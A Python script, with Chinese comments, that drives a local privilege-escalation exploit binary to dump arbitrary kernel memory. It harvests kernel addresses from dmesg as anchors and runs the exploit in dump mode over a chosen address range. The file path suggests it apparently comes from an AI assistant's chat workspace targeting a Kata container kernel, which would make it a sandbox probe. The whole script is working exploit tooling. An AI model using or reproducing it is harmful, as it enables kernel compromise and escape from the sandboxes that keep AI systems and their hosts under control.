#!/usr/bin/env python3
"""读原语 dump 任意区间：rdump.py <起始VA> <长度> <输出文件>"""
import os, re, subprocess, sys

POC = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc"
LPE = POC + "/bin/lpe2"

def cands():
    t = subprocess.run("dmesg", shell=True, capture_output=True, text=True).stdout
    out, seen = [], set()
    for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", t):
        v = int(x, 16) & ~0xFFF
        if 0xffff800000000000 <= v < 0xffffffff00000000 and v not in seen:
            seen.add(v); out.append(v)
    return out

def rd(anchor, base, ln, out):
    if os.path.exists(out): os.remove(out)
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump", DUMP_BASE=hex(base),
               DUMP_LEN=str(ln), GAP_SKIP="0", OUTFILE=out)
    subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=180)
    return os.path.exists(out) and os.path.getsize(out) or 0

if __name__ == "__main__":
    base, ln, out = int(sys.argv[1], 16), int(sys.argv[2], 0), sys.argv[3]
    for a in cands()[:12]:
        n = rd(a, base, ln, out)
        if n >= ln * 0.9:
            print("anchor=%#x 读出 %d/%d 字节" % (a, n, ln)); break
    else:
        print("失败：所有锚点都没读全")
